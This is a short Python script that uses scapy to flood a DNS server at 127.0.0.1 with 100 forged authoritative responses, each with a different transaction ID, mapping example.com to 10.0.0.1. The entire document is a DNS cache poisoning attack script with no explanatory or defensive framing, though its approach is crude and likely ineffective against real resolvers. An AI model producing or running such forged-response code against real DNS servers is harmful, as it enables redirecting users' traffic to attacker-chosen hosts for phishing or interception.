
from scapy.all import DNS, DNSQR, DNSRR, IP, UDP, send

# Set the target domain and the IP to redirect to
target_domain = "example.com"
redirect_ip = "10.0.0.1"

# Set the DNS server to attack
dns_server = "127.0.0.1"

# Craft and send a flood of forged DNS responses with different transaction IDs
for i in range(1, 101):  # Send 100 packets
    dns_response = IP(dst=dns_server) / \
                   UDP(dport=53) / \
                   DNS(
                       id=i,  # The transaction ID must match the request
                       qr=1,      # This is a response
                       aa=1,      # This is an authoritative answer
                       qd=DNSQR(qname=target_domain),
                       an=DNSRR(rrname=target_domain, rdata=redirect_ip)
                   )
    # Send the forged response
    send(dns_response, iface="lo", verbose=0)

print(f"Sent 100 forged DNS responses for {target_domain} to {redirect_ip}")
